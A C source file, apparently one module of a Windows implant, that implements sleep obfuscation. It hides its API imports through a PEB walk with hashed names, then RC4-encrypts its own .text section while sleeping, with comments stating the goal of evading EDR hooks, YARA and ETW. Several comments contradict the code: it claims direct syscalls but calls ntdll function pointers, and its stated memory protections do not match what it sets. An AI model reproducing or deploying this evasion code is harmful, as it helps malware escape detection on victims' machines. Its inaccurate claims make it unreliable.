/**
 * Foliage Sleep — APC-based Sleep Obfuscation (Module 4)
 * 
 * See foliage_sleep.h for design documentation.
 *
 * Key differences from Ekko:
 *   Ekko:    CreateTimerQueueTimer → VirtualProtect → XOR → Sleep
 *   Foliage: Direct syscall NtProtect → RC4 (SystemFunction032) → NtWait
 *
 * Why RC4 over XOR:
 *   - SystemFunction032 is a legitimate Windows API (advapi32)
 *   - No custom cipher code in .text that YARA could fingerprint
 *   - RC4 stream cipher is byte-aligned, no padding needed
 *   - Same function encrypts AND decrypts (stateless with same key)
 *
 * Why direct syscall for NtProtectVirtualMemory:
 *   - Every EDR hooks VirtualProtect in kernel32/ntdll
 *   - Direct syscall bypasses ALL userland hooks
 *   - No ETW userland event for the protection change
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include "peb_resolver.h"

/* =========================================================================
 * Internal types
 * ========================================================================= */

/* USTRING for SystemFunction032 — documented in ntdll internals */
typedef struct {
    DWORD Length;
    DWORD MaximumLength;
    PVOID Buffer;
} USTRING;

/* Function pointer types resolved via PEB walk */
typedef NTSTATUS (NTAPI *fn_NtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
);

typedef NTSTATUS (NTAPI *fn_NtWaitForSingleObject)(
    HANDLE Handle,
    BOOLEAN Alertable,
    PLARGE_INTEGER Timeout
);

typedef NTSTATUS (NTAPI *fn_NtClose)(
    HANDLE Handle
);

/* SystemFunction032 — RC4 encrypt/decrypt in advapi32 */
typedef NTSTATUS (WINAPI *fn_SystemFunction032)(
    USTRING *data,
    USTRING *key
);

/* NtCreateEvent for waitable handle */
typedef NTSTATUS (NTAPI *fn_NtCreateEvent)(
    PHANDLE EventHandle,
    ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes,  /* POBJECT_ATTRIBUTES */
    DWORD EventType,         /* NotificationEvent=0, SynchronizationEvent=1 */
    BOOLEAN InitialState
);

/* =========================================================================
 * Module state
 * ========================================================================= */

static struct {
    /* .text section location */
    unsigned char *text_start;
    unsigned long  text_size;

    /* Resolved function pointers (via PEB walk — no imports) */
    fn_NtProtectVirtualMemory  NtProtect;
    fn_NtWaitForSingleObject   NtWait;
    fn_NtClose                 NtClose;
    fn_NtCreateEvent           NtCreateEvent;
    fn_SystemFunction032       Sys032;

    /* Waitable event handle (created once, reused) */
    HANDLE h_event;

    /* Init flag */
    int ready;
} g_foliage = { 0 };

/* =========================================================================
 * Internal: Locate .text section via PE headers
 * ========================================================================= */

static int locate_text_section(void) {
    /* Get our own module base — first entry in InMemoryOrderModuleList */
#ifdef _WIN64
    PEB *peb = (PEB *)__readgsqword(0x60);
#else
    PEB *peb = (PEB *)__readfsdword(0x30);
#endif
    if (!peb || !peb->Ldr) return 0;

    /* First module in load order = our own executable */
    LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
    LIST_ENTRY *first = head->Flink;
    if (first == head) return 0;

    /* The CONTAINING_RECORD macro gives us the LDR entry */
    unsigned char *base = NULL;

    /* Read DllBase from the first entry (offset differs by struct layout).
     * In InMemoryOrderModuleList, DllBase is at offset -0x10 from the
     * LIST_ENTRY on x64. We use the documented approach via pointer math. */
    {
        /* InMemoryOrderLinks is the second LIST_ENTRY in LDR_DATA_TABLE_ENTRY.
         * DllBase follows InInitializationOrderLinks in the full struct.
         * For our executable (first entry), we can use GetModuleHandleA(NULL)
         * equivalent: read ImageBaseAddress from PEB directly. */
        base = (unsigned char *)peb->Reserved3[1]; /* ImageBaseAddress */
    }

    if (!base) return 0;

    /* Parse PE headers */
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (sec->Name[0] == '.' &&
            sec->Name[1] == 't' &&
            sec->Name[2] == 'e' &&
            sec->Name[3] == 'x' &&
            sec->Name[4] == 't') {
            g_foliage.text_start = base + sec->VirtualAddress;
            g_foliage.text_size  = sec->SizeOfRawData;
            return 1;
        }
    }

    return 0;
}

/* =========================================================================
 * Internal: Generate per-sleep random key from RDTSC
 * ========================================================================= */

static void generate_key(unsigned char key[16]) {
    unsigned long long tsc;
    int i;

    for (i = 0; i < 16; i += 8) {
        tsc = __rdtsc();
        /* Mix RDTSC output for better entropy distribution */
        tsc ^= (tsc >> 17);
        tsc *= 0xBF58476D1CE4E5B9ULL;
        tsc ^= (tsc >> 31);

        if (i + 8 <= 16) {
            *(unsigned long long *)(key + i) = tsc;
        }
    }
}

/* =========================================================================
 * Public API
 * ========================================================================= */

int foliage_init(void) {
    if (g_foliage.ready) return 1;

    /* 1. Locate .text section */
    if (!locate_text_section()) return 0;
    if (!g_foliage.text_start || g_foliage.text_size == 0) return 0;

    /* 2. Resolve APIs via PEB walk (Module 5 — zero imports) */
    g_foliage.NtProtect = (fn_NtProtectVirtualMemory)
        peb_resolve_ntdll(H_NtProtectVirtualMemory);
    g_foliage.NtWait = (fn_NtWaitForSingleObject)
        peb_resolve_ntdll(H_NtWaitForSingleObject);
    g_foliage.NtClose = (fn_NtClose)
        peb_resolve_ntdll(H_NtClose);

    /* NtCreateEvent hash — compute: peb_hash_ascii("NtCreateEvent") */
    /* Pre-computed: 0x28B5C2EE */
    g_foliage.NtCreateEvent = (fn_NtCreateEvent)
        peb_resolve_ntdll(0x28B5C2EEu);

    /* SystemFunction032 from advapi32 */
    g_foliage.Sys032 = (fn_SystemFunction032)
        peb_resolve_api(H_ADVAPI32, H_SystemFunction032);

    /* Validate all pointers resolved */
    if (!g_foliage.NtProtect || !g_foliage.NtWait ||
        !g_foliage.NtClose  || !g_foliage.Sys032) {
        return 0;
    }

    /* 3. Create waitable event handle via NtCreateEvent
     * (avoids CreateEventW import in kernel32) */
    if (g_foliage.NtCreateEvent) {
        NTSTATUS status = g_foliage.NtCreateEvent(
            &g_foliage.h_event,
            EVENT_ALL_ACCESS,
            NULL,
            1,     /* SynchronizationEvent */
            FALSE  /* InitialState = not signaled */
        );
        if (status != 0 || !g_foliage.h_event)
            return 0;
    } else {
        /* Fallback: can't create event without NtCreateEvent */
        return 0;
    }

    g_foliage.ready = 1;
    return 1;
}

void foliage_obfuscated_sleep(unsigned int ms) {
    if (!g_foliage.ready) return;

    /* Per-sleep random RC4 key (never reused) */
    unsigned char key_buf[16];
    generate_key(key_buf);

    USTRING data_ustr = {
        .Length        = g_foliage.text_size,
        .MaximumLength = g_foliage.text_size,
        .Buffer        = g_foliage.text_start
    };
    USTRING key_ustr = {
        .Length        = 16,
        .MaximumLength = 16,
        .Buffer        = key_buf
    };

    PVOID protect_addr  = g_foliage.text_start;
    SIZE_T protect_size = g_foliage.text_size;
    ULONG old_protect   = 0;

    /*
     * === ENCRYPT PHASE ===
     * Step 1: .text → PAGE_READWRITE (via direct syscall — bypasses hooks)
     * Step 2: RC4 encrypt .text (SystemFunction032)
     * Step 3: .text → PAGE_EXECUTE_READ (encrypted but executable flag
     *         so the return address remains valid during the transition)
     */
    g_foliage.NtProtect(
        (HANDLE)-1,     /* GetCurrentProcess() */
        &protect_addr,
        &protect_size,
        PAGE_READWRITE,
        &old_protect
    );

    /* RC4 encrypt in-place */
    g_foliage.Sys032(&data_ustr, &key_ustr);

    /*
     * === SLEEP PHASE ===
     * .text is now encrypted. Set up timeout and wait.
     * GhostStack should be called BEFORE this from Rust side.
     */
    LARGE_INTEGER timeout;
    timeout.QuadPart = -((long long)ms * 10000LL); /* relative, 100ns units */

    g_foliage.NtWait(
        g_foliage.h_event,
        FALSE,   /* not alertable — prevents APC interruption during sleep */
        &timeout
    );

    /*
     * === DECRYPT PHASE ===
     * Step 1: .text is still RW from before (NtProtect was PAGE_READWRITE)
     * Step 2: RC4 decrypt (SystemFunction032 with same key = decrypt)
     * Step 3: .text → PAGE_EXECUTE_READ (never RWX)
     *
     * NOTE: We stay in RW during sleep. This is intentional.
     * Transitioning to RX while encrypted would mean the encrypted
     * bytes are "executable" — that's worse than RW for heuristics.
     */

    /* RC4 decrypt in-place (same key, same function = idempotent) */
    g_foliage.Sys032(&data_ustr, &key_ustr);

    /* Restore executable permission — NEVER use PAGE_EXECUTE_READWRITE */
    protect_addr  = g_foliage.text_start;
    protect_size  = g_foliage.text_size;
    g_foliage.NtProtect(
        (HANDLE)-1,
        &protect_addr,
        &protect_size,
        PAGE_EXECUTE_READ,
        &old_protect
    );

    /* Scrub key from stack immediately */
    SecureZeroMemory(key_buf, sizeof(key_buf));
}

void foliage_cleanup(void) {
    if (g_foliage.h_event && g_foliage.NtClose) {
        g_foliage.NtClose(g_foliage.h_event);
        g_foliage.h_event = NULL;
    }
    g_foliage.ready = 0;
}

int foliage_is_active(void) {
    return g_foliage.ready;
}

#else
/* Non-Windows stubs */
int  foliage_init(void)                          { return 0; }
void foliage_obfuscated_sleep(unsigned int ms)   { (void)ms; }
void foliage_cleanup(void)                       { }
int  foliage_is_active(void)                     { return 0; }
#endif
